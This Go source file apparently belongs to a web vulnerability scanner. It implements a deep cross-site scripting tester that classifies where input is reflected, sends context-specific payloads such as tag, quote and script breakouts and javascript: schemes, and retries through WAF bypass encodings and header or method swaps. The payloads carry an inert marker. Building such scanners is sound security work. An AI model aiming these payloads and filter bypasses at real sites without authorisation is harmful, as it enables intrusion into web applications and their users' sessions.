// XSS deep runner (plan/89 v2): reflection is NOT a finding —
// only a payload that lands in an EXECUTABLE position is. The v1
// runner sent one unique marker per point and classified the
// reflection context; it never sent a real payload, never followed
// a second request, and never watched a callback. v2 keeps the
// context skeleton and adds, per point, cheap-first:
// (1) reflect — the fixed inert marker, context classified
// (script / event-handler / attr-unquoted / attr-quoted / href /
// html-text / style / raw-text / comment); (2) payload — a real
// exploit payload per context (tag, quote-breakout, javascript:
// scheme, JS-breakout, style/raw-text breakout); (3) bypass
// ladder — on a filter, at most 2 encodings (case-mix,
// entities); (4) stored — POST points only: submit, then
// re-fetch the view page; (5) blind — POST points only, via
// OAST (skipped with a note when no OAST URL is configured);
// (6) dom — a static sink scan over the app's JS chunks
// (TaintTrace: a tainted source reaching a sink), once per run.
// The marker is the fixed inert token SHIKARI_XSS_7x9 — never
// alert(1), never real exfiltration. One candidate per (point,
// context, scenario). Own budget XSSDeepCap=600. GET query +
// POST form + POST JSON + HEADER + COOKIE points.
package pack

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/url"
	"regexp"
	"strings"
	"time"

	"shikari/core"
	"shikari/core/gate"
	"shikari/core/oast"
	"shikari/core/sessions"
	"shikari/core/waf"
	"shikari/discovery"
)

// XSSDeepCap is the deep XSS runner's own probe budget.
// 600: a clean point costs ~2 probes (reflect + payload), a
// filtered point ~4 (reflect + payload + 2 bypass), a POST
// point up to 7 (reflect + payload + bypass + stored submit +
// view re-fetch + blind submit). The twin's ~35 input points +
// ~30 header points need ~200; 600 leaves room.
const XSSDeepCap = 600

// xssMarker is the fixed inert token every XSS v2 probe carries.
// Never alert(1), never real exfiltration: execution proof is
// the marker's presence in an executable position, not a bare
// echo.
const xssMarker = "SHIKARI_XSS_7x9"

// xssUniqueMarker mints a per-point canary (xss lane 2026-12-18):
// the fixed marker alone cross-contaminated points - a payload
// stored by point A satisfied point B's stored view check, and a
// page already containing the fixed token faked a reflection.
// Every point (and every reconfirm) now carries its own suffix;
// the payload SHAPE is unchanged, so reconfirm needs no token
// from the proof.
func xssUniqueMarker() string {
	b := make([]byte, 4)
	if _, err := rand.Read(b); err != nil {
		return xssMarker
	}
	return xssMarker + "_" + hex.EncodeToString(b)
}

// xssDOMCap bounds the static DOM-sink candidates: one per
// (chunk, sink), at most this many per run.
const xssDOMCap = 5

// XSSDeepStats is what the deep XSS run reports.
type XSSDeepStats struct {
	Points       int  `json:"points"`
	Probes       int  `json:"probes"`
	Capped       bool `json:"capped"`
	POSTPoints   int  `json:"post_points"`
	HeaderPoints int  `json:"header_points"`
	CookiePoints int  `json:"cookie_points"`
	Reflections  int  `json:"reflections"`
	Exploitable  int  `json:"exploitable"`
	NotExploit   int  `json:"not_exploitable"`
	PayloadHits  int  `json:"payload_hits"`
	BypassHits   int  `json:"bypass_hits"`
	StoredHits   int  `json:"stored_hits"`
	BlindHits    int  `json:"blind_hits"`
	DOMHits      int  `json:"dom_hits"`
	// WAF bypass (Resilience Phase B): attempts the Session
	// consumed, attempts whose response stopped being
	// blocked, attempts still blocked, and JS-challenge
	// responses seen (0 retries for those).
	WAFAttempts   int `json:"waf_attempts"`
	WAFWorked     int `json:"waf_worked"`
	WAFBlocked    int `json:"waf_blocked"`
	WAFChallenges int `json:"waf_challenges"`
}

// xssDeepPoint is one injectable point.
type xssDeepPoint struct {
	target  string
	param   string
	kind    string // "query" | "post-form" | "post-json" | "header" | "cookie"
	action  string
	page    string
	header  string   // kind=header only: the header name
	cookies string   // kind=cookie only: the full session Cookie header to preserve
	cookie  string   // kind=cookie only: the session's current value for this cookie
	fields  []string // post-form/post-json only: all fields (full-body sends)
}

// xssHeaderNames are the headers the deep runner tests (SQLi v2
// found SQLi in a User-Agent; an XSS can hide in the same place
// — a logged UA reflected into an admin page).
var xssHeaderNames = []string{"User-Agent", "Referer", "X-Forwarded-For"}

// CollectXSSDeepPoints gathers injectable points from the
// inventory: GET query params, POST form fields, POST JSON fields,
// plus header points (3 per endpoint that processes input) and
// cookie points (one per session cookie name, per endpoint;
// skipped with a note when there is no session cookie).
func CollectXSSDeepPoints(inv discovery.Inventory, sessionCookie string) ([]xssDeepPoint, []string) {
	var out []xssDeepPoint
	var skips []string
	for _, ep := range huntSurfaceEndpoints(inv, "xss-deep") {
		for _, p := range ep.Params {
			out = append(out, xssDeepPoint{target: stripQuery(ep.URL), param: p, kind: "query", page: ep.URL})
		}
		for _, f := range ep.Forms {
			action := resolveRef(ep.URL, f.Action)
			if strings.ToUpper(f.Method) != "POST" {
				// GET form fields are query points on the action
				// (xss lane: they were silently dropped, so a
				// search form the crawler only saw as a form -
				// never as a param URL - was never probed).
				for _, in := range f.Inputs {
					out = append(out, xssDeepPoint{target: stripQuery(action), param: in, kind: "query", page: ep.URL})
				}
				continue
			}
			for _, in := range f.Inputs {
				out = append(out, xssDeepPoint{target: stripQuery(action), param: in, kind: "post-form", action: stripQuery(action), page: ep.URL, fields: f.Inputs})
			}
		}
		for _, jf := range ep.JSONFields {
			out = append(out, xssDeepPoint{target: stripQuery(ep.URL), param: jf, kind: "post-json", action: stripQuery(ep.URL), page: ep.URL, fields: ep.JSONFields})
		}
		// Header points: the same three headers on every endpoint
		// that processes input. A header is only interesting
		// where the app does something with input.
		if len(ep.Params) > 0 || len(ep.Forms) > 0 || len(ep.JSONFields) > 0 {
			for _, h := range xssHeaderNames {
				out = append(out, xssDeepPoint{target: stripQuery(ep.URL), param: "header:" + h, kind: "header", page: ep.URL, header: h})
			}
		}
	}
	// Cookie points: one per session cookie name, on every
	// endpoint. The session cookie is the source of the names
	// (same as SQLi v2: no Set-Cookie capture exists anywhere).
	if sessionCookie == "" {
		skips = append(skips, "xss-deep: no session cookie — cookie points skipped")
		return dedupXSSPoints(out), skips
	}
	cookies, err := sessions.ParseHeaderCookies(sessionCookie)
	if err != nil || len(cookies) == 0 {
		skips = append(skips, "xss-deep: session cookie unparsable — cookie points skipped")
		return dedupXSSPoints(out), skips
	}
	if len(cookies) > 5 {
		skips = append(skips, fmt.Sprintf("xss-deep: %d session cookies — testing the first 5 only", len(cookies)))
		cookies = cookies[:5]
	}
	for _, ep := range huntSurfaceEndpointsMode(inv, "xss-deep-cookies", false) {
		for _, ck := range cookies {
			out = append(out, xssDeepPoint{target: stripQuery(ep.URL), param: "cookie:" + ck.Name, kind: "cookie", page: ep.URL, cookies: sessionCookie, cookie: ck.Value})
		}
	}
	return dedupXSSPoints(out), skips
}

// dedupXSSPoints collapses duplicate points (same target, kind,
// param, action): the inventory routinely lists one endpoint
// under several rows, and each duplicate burned probe budget
// and could emit a duplicate candidate for one sink.
func dedupXSSPoints(in []xssDeepPoint) []xssDeepPoint {
	seen := map[string]bool{}
	var out []xssDeepPoint
	for _, pt := range in {
		key := pt.kind + "\x00" + pt.target + "\x00" + pt.param + "\x00" + pt.action
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, pt)
	}
	return out
}

// xssBenignFieldValue returns the benign sibling value for a
// form/JSON field in a full-body send: id-like fields get "1" (a
// valid lookup key — Juice Shop's review needs a numeric
// productId), everything else gets the baseline marker.
func xssBenignFieldValue(name string) string {
	lower := strings.ToLower(name)
	if lower == "id" || strings.HasSuffix(lower, "id") {
		return "1"
	}
	return BaselineMarker
}

// xssContext is the classification of a reflection's sink.
type xssContext struct {
	kind        string // "script" | "event-handler" | "attr-unquoted" | "attr-quoted" | "href" | "html-text" | "style" | "raw-text" | "comment" | "escaped" | "unknown"
	exploitable bool   // true when a payload path exists for this context (v2: attr-quoted HAS one — the quote breakout; v1 said no)
	detail      string
	tag         string // raw-text only: "title" | "textarea"
}

// classifyXSSContext looks at the HTML around a reflection
// (the marker's offset in the body) and classifies the sink.
// `before` is the body text before the marker. The classification
// is static (no browser); a live DOM check is still the final
// confirmation. v2 additions over v1: raw-text elements
// (<style>, <title>, <textarea>) are their own contexts — a tag
// payload inside them does not execute (it needs a breakout);
// href/src attributes are their own context (a javascript:
// scheme executes on click); attr-quoted is exploitable (the
// quote breakout, research gap #6). The containing attribute
// is the one from the LAST '=' before the marker, not any on*
// handler elsewhere in the tag (v1's loop misclassified a tag
// that had both a handler and the reflected attribute).
func classifyXSSContext(body string, off int, marker string) xssContext {
	before := body[:off]
	// Comment: the nearest open <!-- is after the last -->.
	lastOpen := strings.LastIndex(before, "<!--")
	lastClose := strings.LastIndex(before, "-->")
	if lastOpen > lastClose {
		return xssContext{kind: "comment", exploitable: false, detail: "inside an HTML comment"}
	}
	lowerBefore := strings.ToLower(before)
	// Script: the nearest open <script is after the last
	// </script>.
	lastScriptOpen := strings.LastIndex(lowerBefore, "<script")
	lastScriptClose := strings.LastIndex(lowerBefore, "</script")
	if lastScriptOpen > lastScriptClose {
		return xssContext{kind: "script", exploitable: true, detail: "inside a <script> block"}
	}
	// Style: inside a <style> block the reflection is CSS text,
	// not HTML — a tag payload does not execute there (it needs
	// a </style> breakout, which the payload step tries).
	lastStyleOpen := strings.LastIndex(lowerBefore, "<style")
	lastStyleClose := strings.LastIndex(lowerBefore, "</style")
	if lastStyleOpen > lastStyleClose {
		return xssContext{kind: "style", exploitable: true, detail: "inside a <style> block (CSS context — needs a breakout)"}
	}
	// Raw-text elements: <title> and <textarea> parse no tags
	// until their close tag — same breakout rule as <style>.
	for _, tag := range []string{"title", "textarea"} {
		lastOpen := strings.LastIndex(lowerBefore, "<"+tag)
		lastClose := strings.LastIndex(lowerBefore, "</"+tag)
		if lastOpen > lastClose {
			return xssContext{kind: "raw-text", exploitable: true, detail: "inside a <" + tag + "> raw-text element (needs a breakout)", tag: tag}
		}
	}
	// Tag context: are we inside a tag (after a '<' that has no
	// closing '>' yet)? Find the last '<' and the last '>'.
	lastLT := strings.LastIndex(before, "<")
	lastGT := strings.LastIndex(before, ">")
	if lastLT > lastGT {
		tagSoFar := before[lastLT:]
		// The containing attribute is the one from the last '='
		// before the marker.
		eq := strings.LastIndex(tagSoFar, "=")
		if eq < 0 {
			return xssContext{kind: "unknown", exploitable: false, detail: "inside a tag, no attribute value"}
		}
		// Attribute name: the identifier before the '=', skipping
		// spaces.
		i := eq - 1
		for i >= 0 && (tagSoFar[i] == ' ' || tagSoFar[i] == '\t' || tagSoFar[i] == '\n' || tagSoFar[i] == '\r') {
			i--
		}
		j := i
		for j >= 0 && (tagSoFar[j] == '-' || tagSoFar[j] == '_' || tagSoFar[j] == ':' || (tagSoFar[j] >= 'a' && tagSoFar[j] <= 'z') || (tagSoFar[j] >= 'A' && tagSoFar[j] <= 'Z') || (tagSoFar[j] >= '0' && tagSoFar[j] <= '9')) {
			j--
		}
		attrName := strings.ToLower(tagSoFar[j+1 : i+1])
		// Event handler: the containing attribute is on*.
		if strings.HasPrefix(attrName, "on") {
			return xssContext{kind: "event-handler", exploitable: true, detail: "inside an event handler attribute (" + attrName + ")"}
		}
		// href/src/action: a javascript: scheme in the value
		// executes on click (GitLab #526325 — no tag at all,
		// the scheme IS the payload).
		if attrName == "href" || attrName == "src" || attrName == "action" {
			return xssContext{kind: "href", exploitable: true, detail: "inside an href/src attribute (a javascript: scheme executes on click)"}
		}
		// Attribute value: after the '=' — quoted or unquoted?
		val := strings.TrimSpace(tagSoFar[eq+1:])
		if strings.HasPrefix(val, "\"") || strings.HasPrefix(val, "'") {
			return xssContext{kind: "attr-quoted", exploitable: true, detail: "inside a quoted attribute value (try a quote break-out)"}
		}
		return xssContext{kind: "attr-unquoted", exploitable: true, detail: "inside an unquoted attribute value"}
	}
	// HTML text: between tags. A tag payload executes here.
	return xssContext{kind: "html-text", exploitable: true, detail: "in raw HTML text between tags"}
}

// xssContextExecutable reports whether a marker sitting in this
// context is in an executable position (the payload's own
// structure counts: a <svg onload= marker IS in an
// event-handler context).
func xssContextExecutable(kind string) bool {
	switch kind {
	case "script", "event-handler", "attr-unquoted", "html-text", "href":
		return true
	}
	return false
}

// xssPayloadForContext returns the exploit payload for a
// reflection context. The marker is the fixed inert token —
// never alert(1): the payload's SHAPE is the exploit, the
// marker only proves it landed in an executable position.
func xssPayloadForContext(ctx xssContext, marker string) (string, bool) {
	switch ctx.kind {
	case "html-text":
		return "<svg/onload=" + marker + ">", true
	case "script":
		return "';" + marker + ";//", true
	case "event-handler":
		// The reflection is already the handler body (JS) —
		// the marker itself is the payload.
		return marker, true
	case "attr-unquoted":
		return "x onmouseover=" + marker, true
	case "attr-quoted":
		return "\" onmouseover=" + marker, true
	case "href":
		return "javascript:" + marker, true
	case "style":
		return "</style><svg/onload=" + marker + ">", true
	case "raw-text":
		if ctx.tag == "textarea" {
			return "</textarea><svg/onload=" + marker + ">", true
		}
		return "</title><svg/onload=" + marker + ">", true
	}
	return "", false
}

// xssRenderable reports whether a response can render HTML at
// all (xss lane 2026-12-18): a payload echoed verbatim in a
// JSON / text/plain / XML body is data, not a landing - the
// browser never parses it as markup (the post-json points made
// this the runner's biggest FP class: every JSON echo of the
// tag payload classified its marker as event-handler). Only
// text/html / XHTML, or a missing Content-Type with an
// HTML-looking body, counts. A JSON body shape is refused even
// when the server mislabels it text/html.
func xssRenderable(res *core.Result) bool {
	if res == nil {
		return false
	}
	trimmed := strings.TrimSpace(res.Body)
	if strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
		return false
	}
	ct := strings.ToLower(res.Headers.Get("Content-Type"))
	if ct == "" {
		return strings.HasPrefix(trimmed, "<")
	}
	return strings.Contains(ct, "text/html") || strings.Contains(ct, "application/xhtml")
}

// xssCSPBlocksInline reports whether the response CSP forbids
// inline event handlers / inline script (script-src or
// default-src present without 'unsafe-inline'). A landed
// payload under such a policy is a real sink whose execution
// is policy-blocked today - confidence drops, the candidate
// stays (policies change, and other vectors may not be inline).
func xssCSPBlocksInline(res *core.Result) bool {
	if res == nil {
		return false
	}
	csp := strings.ToLower(res.Headers.Get("Content-Security-Policy"))
	if csp == "" {
		return false
	}
	for _, directive := range strings.Split(csp, ";") {
		directive = strings.TrimSpace(directive)
		if strings.HasPrefix(directive, "script-src") || strings.HasPrefix(directive, "default-src") {
			return !strings.Contains(directive, "'unsafe-inline'")
		}
	}
	return false
}

// xssOccurrenceEnclosed reports whether the payload occurrence
// at start is enclosed by a context that neutralises it even
// though the marker's own classification looks executable:
// inside a quoted attribute value of an OUTER tag
// (<div title="<svg/onload=...>"> - the payload is attribute
// text, its own onload= fooled the classifier), inside a
// <script> string/comment for a tag payload, or inside
// style/title/textarea without the matching breakout prefix.
func xssOccurrenceEnclosed(body string, start int, payload string) bool {
	before := body[:start]
	lowerBefore := strings.ToLower(before)
	// Comment enclosure.
	if strings.LastIndex(before, "<!--") > strings.LastIndex(before, "-->") {
		return true
	}
	// Script enclosure: a tag/scheme/attr payload inside a
	// script block is JS text. The script-breakout payload
	// itself (';MARKER;//) is judged by its quote state below.
	if !strings.HasPrefix(payload, "';") &&
		strings.LastIndex(lowerBefore, "<script") > strings.LastIndex(lowerBefore, "</script") {
		return true
	}
	// Raw-text / style enclosure without the breakout prefix.
	for _, tag := range []string{"style", "title", "textarea"} {
		if strings.HasPrefix(strings.ToLower(payload), "</"+tag+">") {
			continue
		}
		if strings.LastIndex(lowerBefore, "<"+tag) > strings.LastIndex(lowerBefore, "</"+tag) {
			return true
		}
	}
	// Quoted attribute enclosure: inside a tag, scan the tag
	// text before the payload tracking quote state; an open
	// quote means the payload sits inside that attribute
	// value. The quote-breakout payload (" onmouseover=) is
	// the exception - its leading quote CLOSES a double-quoted
	// value, so it is enclosed only when the open quote is a
	// single quote (which its double quote cannot close).
	lastLT := strings.LastIndex(before, "<")
	if lastLT > strings.LastIndex(before, ">") {
		tagText := before[lastLT:]
		var quote byte
		for i := 0; i < len(tagText); i++ {
			c := tagText[i]
			if quote != 0 {
				if c == quote {
					quote = 0
				}
				continue
			}
			if c == '"' || c == '\'' {
				quote = c
			}
		}
		if quote != 0 {
			if strings.HasPrefix(payload, "\" onmouseover=") && quote == '"' {
				return false
			}
			return true
		}
		// Unquoted-attr breakout payload must actually be
		// inside a tag (checked here) - outside a tag the
		// "x onmouseover=" text is inert page text.
		return false
	}
	// Outside any tag: attr-breakout payloads are inert text.
	if strings.HasPrefix(payload, "\" onmouseover=") || strings.HasPrefix(payload, "x onmouseover=") {
		return true
	}
	return false
}

// xssSchemeLanded judges a javascript: payload occurrence: it
// executes only as the START of an href/action attribute value
// (a scheme buried in a query value, a path, or an img src
// never runs). The text before the occurrence must end with
// href=/action= plus an optional quote and spaces.
func xssSchemeLanded(body string, start int) bool {
	before := strings.ToLower(body[:start])
	before = strings.TrimRight(before, " \t\r\n\"'")
	return strings.HasSuffix(before, "href=") || strings.HasSuffix(before, "action=")
}

// xssScriptBreakoutLanded judges a ';MARKER;// occurrence: it
// executes only inside a single-quoted JS string in a script
// block. Quote state is scanned from the script open tag,
// honouring backslash escapes; a double-quoted or template
// string, a comment, or plain code position does not count.
func xssScriptBreakoutLanded(body string, start int) bool {
	lower := strings.ToLower(body[:start])
	open := strings.LastIndex(lower, "<script")
	if open < 0 || open < strings.LastIndex(lower, "</script") {
		return false
	}
	seg := body[open:start]
	if gt := strings.Index(seg, ">"); gt >= 0 {
		seg = seg[gt+1:]
	}
	var quote byte
	for i := 0; i < len(seg); i++ {
		c := seg[i]
		if quote != 0 {
			if c == '\\' {
				i++
				continue
			}
			if c == quote {
				quote = 0
			}
			continue
		}
		if c == '"' || c == '\'' || c == '`' {
			quote = c
		}
	}
	return quote == '\''
}

// xssPayloadLanded reports whether a sent payload is present
// verbatim in the response AND its marker sits in an executable
// context. A verbatim echo inside a comment, a style block or a
// quoted attribute that was not broken out of is NOT a landing.
// Xss lane 2026-12-18: the occurrence itself is judged, not
// only the marker - enclosed occurrences (quoted outer
// attribute, script string, raw-text), buried javascript:
// schemes and wrong-quote breakouts no longer count.
func xssPayloadLanded(body, payload, marker string) bool {
	trimmed := strings.TrimSpace(body)
	if strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
		return false
	}
	searchFrom := 0
	for {
		rel := strings.Index(body[searchFrom:], payload)
		if rel < 0 {
			return false
		}
		start := searchFrom + rel
		if strings.HasPrefix(payload, "javascript:") {
			if xssSchemeLanded(body, start) {
				return true
			}
			searchFrom = start + 1
			continue
		}
		if strings.HasPrefix(payload, "';") {
			if xssScriptBreakoutLanded(body, start) {
				return true
			}
			searchFrom = start + 1
			continue
		}
		if xssOccurrenceEnclosed(body, start, payload) {
			searchFrom = start + 1
			continue
		}
		markerOff := start + strings.Index(payload, marker)
		if ctx := classifyXSSContext(body, markerOff, marker); xssContextExecutable(ctx.kind) {
			return true
		}
		searchFrom = start + 1
	}
}

// xssBypassForms returns the (sent, landed) forms of a payload
// under a bypass encoding. case-mix: the sent value IS the
// payload (tag/event names mixed-case — HTML is
// case-insensitive). entities: the sent value is entity-encoded
// and the LANDED form is the decoded payload (the app decodes
// entities after filtering — Imgur #484434).
func xssBypassForms(payload, encoding string) (sent, landed string) {
	switch encoding {
	case "case-mix":
		r := strings.NewReplacer("<svg", "<SvG", "onload", "oNlOaD", "onmouseover", "oNmOuSeOvEr", "<script", "<ScRiPt")
		sent = r.Replace(payload)
		return sent, sent
	case "entities":
		r := strings.NewReplacer("<", "&#60;", ">", "&#62;")
		return r.Replace(payload), payload
	}
	return payload, payload
}

// xssDeepSend sends one value to one point and returns the
// response. POST points send the FULL body (every field benign
// except the target — a real form/API rejects a single-field
// POST before it ever reaches the sink, the SQLi login-bypass
// lesson); GET query points go through the probe URL (one
// in-scope redirect follow); header points set one header on a
// GET; cookie points send the session cookie with one cookie's
// value replaced (the rest of the session is preserved).
func xssDeepSend(c *core.Client, scope *core.Scope, pt xssDeepPoint, value string, approved bool) *core.Result {
	var res *core.Result
	var err error
	cookieHdr := map[string]string{}
	if pt.cookies != "" && pt.kind != "cookie" {
		cookieHdr["Cookie"] = pt.cookies
	}
	switch pt.kind {
	case "post-form":
		body := url.Values{}
		for _, f := range pt.fields {
			body.Set(f, xssBenignFieldValue(f))
		}
		body.Set(pt.param, value)
		res, err = c.PostFormWithHeaders(pt.action, body, cookieHdr, approved)
	case "post-json":
		m := map[string]string{}
		for _, f := range pt.fields {
			m[f] = xssBenignFieldValue(f)
		}
		m[pt.param] = value
		b, _ := json.Marshal(m)
		res, err = c.PostJSONWithHeaders(pt.action, b, cookieHdr, approved)
	case "header":
		hdr := map[string]string{pt.header: value}
		for k, v := range cookieHdr {
			hdr[k] = v
		}
		_, res, err = fetchProbeHeaders(c, scope, pt.target, hdr)
	case "cookie":
		cookie := withCookieValue(pt.cookies, strings.TrimPrefix(pt.param, "cookie:"), value)
		res, err = c.DoWithCookie("GET", pt.target, approved, cookie)
	default:
		if pt.cookies != "" {
			_, res, err = fetchProbeHeaders(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value), cookieHdr)
		} else {
			_, res, err = fetchProbe(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value))
		}
	}
	if err != nil || res == nil {
		return nil
	}
	return res
}

// xssDeepSendVariant sends one value to one point with a WAF
// bypass variant applied (Resilience Phase B). A zero Variant
// (ID "") is a plain send — identical to xssDeepSend. The
// variant changes the DELIVERY only; the payload value is
// unchanged, except the encoding variants, which use the
// runner's own xssBypassForms (the same two encodings the old
// ladder used — no new encoding is invented here). POST points
// send the FULL body (as xssDeepSend does), not a single field.
// The runner records the returned variant in the proof
// (bypass=<id>) so the reconfirm replays it.
func xssDeepSendVariant(c *core.Client, scope *core.Scope, pt xssDeepPoint, value string, v waf.Variant, approved bool) *core.Result {
	switch v.Family {
	case waf.FamilyEncoding:
		sent, _ := xssBypassForms(value, v.ID)
		return xssDeepSend(c, scope, pt, sent, approved)
	case waf.FamilyHeader:
		return xssDeepSendHeaders(c, scope, pt, value, wafBrowserUAHeadersXSS(pt), approved)
	case waf.FamilyMethod:
		return xssDeepSendMethod(c, scope, pt, value, v.ID, approved)
	case waf.FamilyTiming:
		return xssDeepSend(c, scope, pt, value, approved)
	}
	return xssDeepSend(c, scope, pt, value, approved)
}

// wafBrowserUAHeadersXSS is the header variant's delivery: a
// browser UA + Accept-Language. When the tested header IS
// User-Agent, the payload is the UA, so the variant sets only
// Accept-Language there — the UA itself is never overwritten
// by the variant.
func wafBrowserUAHeadersXSS(pt xssDeepPoint) map[string]string {
	h := map[string]string{"Accept-Language": "en-US,en;q=0.9"}
	if pt.kind == "header" && pt.header == "User-Agent" {
		return h
	}
	h["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
	return h
}

// xssDeepSendHeaders is xssDeepSend with extra headers: the
// header variant's delivery. Query points GET with headers;
// POST points send the full body with headers; header points
// send the tested header plus the extras. Cookie points have
// no header variant (the cookie send API takes no headers) —
// the selector never returns one for them.
func xssDeepSendHeaders(c *core.Client, scope *core.Scope, pt xssDeepPoint, value string, headers map[string]string, approved bool) *core.Result {
	if pt.cookies != "" && pt.kind != "cookie" {
		merged := map[string]string{"Cookie": pt.cookies}
		for k, v := range headers {
			merged[k] = v
		}
		headers = merged
	}
	var res *core.Result
	var err error
	switch pt.kind {
	case "post-form":
		body := url.Values{}
		for _, f := range pt.fields {
			body.Set(f, xssBenignFieldValue(f))
		}
		body.Set(pt.param, value)
		res, err = c.PostFormWithHeaders(pt.action, body, headers, approved)
	case "post-json":
		m := map[string]string{}
		for _, f := range pt.fields {
			m[f] = xssBenignFieldValue(f)
		}
		m[pt.param] = value
		b, _ := json.Marshal(m)
		res, err = c.PostJSONWithHeaders(pt.action, b, headers, approved)
	case "header":
		merged := map[string]string{pt.header: value}
		for k, v := range headers {
			if _, taken := merged[k]; !taken {
				merged[k] = v
			}
		}
		_, res, err = fetchProbeHeaders(c, scope, pt.target, merged)
	default:
		_, res, err = fetchProbeHeaders(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value), headers)
	}
	if err != nil || res == nil {
		return nil
	}
	return res
}

// xssDeepSendMethod is xssDeepSend with the HTTP method swapped
// (the method variant's delivery): a query point's value goes
// as a POST form field (full body, benign siblings), a POST
// point's value goes as a GET query param. Header/cookie
// points have no method variant — the selector never returns
// one for them.
func xssDeepSendMethod(c *core.Client, scope *core.Scope, pt xssDeepPoint, value, variantID string, approved bool) *core.Result {
	var res *core.Result
	var err error
	switch variantID {
	case "post-method":
		body := url.Values{}
		for _, f := range pt.fields {
			body.Set(f, xssBenignFieldValue(f))
		}
		body.Set(pt.param, value)
		res, err = c.PostForm(pt.target, body, approved)
	case "get-method":
		_, res, err = fetchProbe(c, scope, probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, value))
	default:
		return xssDeepSend(c, scope, pt, value, approved)
	}
	if err != nil || res == nil {
		return nil
	}
	return res
}

// xssProofVariant returns the proof token for a bypass variant
// (Resilience Phase B): "encoding=<id>" for encoding variants
// (the pre-Phase-B token, which the reconfirm already replays),
// "bypass=<id>" for header/method variants. A zero Variant —
// including the timing variant "retry-same", whose delivery is
// identical to plain — returns "" (nothing to replay).
func xssProofVariant(v waf.Variant) string {
	switch v.Family {
	case waf.FamilyEncoding:
		return "encoding=" + v.ID
	case waf.FamilyHeader, waf.FamilyMethod:
		return "bypass=" + v.ID
	}
	return ""
}

// xssRemainingEncodings returns the XSS encoding variants the
// probe did NOT try (those after the returned variant in the
// try order), for the filter ladder: the probe tries
// case-mix then entities, then header, then method. A plain
// (zero) variant means the probe never retried, so both
// encodings are left. A non-encoding variant means the probe
// got past the encodings, so none are left.
func xssRemainingEncodings(v waf.Variant) []string {
	encs := []string{"case-mix", "entities"}
	if v.ID == "" {
		return encs
	}
	if v.Family != waf.FamilyEncoding {
		return nil
	}
	for i, e := range encs {
		if e == v.ID {
			return encs[i+1:]
		}
	}
	return encs
}

// xssScriptSrcRe finds <script src="...js"> in an HTML page.
var xssScriptSrcRe = regexp.MustCompile(`<script[^>]+src=["']([^"']+\.js[^"']*)["']`)

// xssCollectJSChunks fetches the app's JS chunks for the DOM
// sink scan: inventory .js endpoints first (FetchJSChunks),
// then script srcs discovered in the inventory's HTML pages
// (same-origin, in-scope only — the seeded Juice Shop inventory
// has no .js endpoints, but its / page loads the Angular
// bundles). At most 20 chunks; chunk bodies come via GetFull
// (4 MiB — the normal 64 KiB client cap would cut large
// bundles mid-file and hide sinks past the cut).
func xssCollectJSChunks(c *core.Client, inv discovery.Inventory, scope *core.Scope) []JSChunk {
	chunks := FetchJSChunks(c, inv, 256)
	seen := map[string]bool{}
	for _, ch := range chunks {
		seen[ch.URL] = true
	}
	for _, ep := range inv.Endpoints {
		if len(chunks) >= 20 {
			break
		}
		res, err := c.Get(ep.URL)
		if err != nil || res == nil || res.Status != 200 {
			continue
		}
		ct := strings.ToLower(res.Headers.Get("Content-Type"))
		if !strings.Contains(ct, "html") && !strings.HasPrefix(strings.TrimSpace(res.Body), "<") {
			continue
		}
		for _, m := range xssScriptSrcRe.FindAllStringSubmatch(res.Body, -1) {
			src := resolveRef(ep.URL, m[1])
			if seen[src] {
				continue
			}
			u, err := url.Parse(src)
			if err != nil || u.Host == "" || !scope.HostAllowed(u.Hostname()) {
				continue
			}
			seen[src] = true
			if r2, err := c.GetFull(src); err == nil && r2 != nil && r2.Status == 200 {
				sum := sha256.Sum256([]byte(r2.Body))
				chunks = append(chunks, JSChunk{URL: src, SHA256: hex.EncodeToString(sum[:]), Size: r2.BodyLength, Body: r2.Body})
			}
			if len(chunks) >= 20 {
				break
			}
		}
	}
	return chunks
}

// xssProof builds the machine-readable proof ref for an XSS v2
// candidate: "<prefix> sha256:<hash> param=<name> kind=<kind>
// scenario=<scenario> context=<ctx>" plus the tokens the
// reconfirm needs (encoding=, method=POST fields=<list>,
// view=<url>, rawtag=<tag>). The payload text is never recorded.
// The prefix is resolved by deepProofRef (R4 §1D.1 fix, same
// helper as the SQLi runner): "magic:xss" only when the value
// resolves to a regenerated magic payload, "deep:xss" otherwise.
// In practice it is always "deep:xss" today — no magic generator
// named "xss" exists (the classes are xss-reflected / xss-stored
// / xss-dom), so every hand-built per-context payload fails
// resolution by construction, and the old direct-sha256 code
// claimed a "magic:xss" ref that the generic reconfirm could
// never load ("magic payload unloadable"). The deep reconfirm
// (ReconfirmXSSDeep) replays from the scenario tokens and never
// loads the hash, so the fallback loses nothing.
func xssProof(value, param, kind, scenario, ctxKind string, extra ...string) string {
	rest := "scenario=" + scenario
	if ctxKind != "" {
		rest += " context=" + ctxKind
	}
	for _, e := range extra {
		if e != "" {
			rest += " " + e
		}
	}
	return deepProofRef("xss", value, param, kind, rest)
}

// RunXSSDeep runs the deep XSS test over the inventory's points.
// It returns candidates, stats, and skip notes. Methods run
// cheap-first and stop at the first confirmation per point:
// reflect (context classification) -> payload (per-context
// exploit) -> bypass ladder (filter, at most 2 encodings) ->
// stored (POST points: submit, re-fetch the view page) -> blind
// (POST points: OAST callback). The DOM sink scan runs once
// after the point loop, even when the inventory has no
// injectable points (a JS-only inventory still has DOM sinks).
// Reflection alone is NEVER a candidate.
// RunXSSDeep runs the deep test at normal depth (Batch 6: the
// zero RunOptions). For aggressive depth use RunXSSDeepOpts.
func RunXSSDeep(c *core.Client, inv discovery.Inventory, scope *core.Scope, approved bool, sessionCookie string) ([]core.Candidate, XSSDeepStats, []string) {
	return RunXSSDeepOpts(c, inv, scope, approved, sessionCookie, core.RunOptions{})
}

// RunXSSDeepOpts is RunXSSDeep with a plumbed-through run-options
// value (cred-lane Batch 6): aggressive mode raises the
// runner's own probe budget via opts.DeepCap, it never
// changes scope, the confirmation gates, or the rate cap.
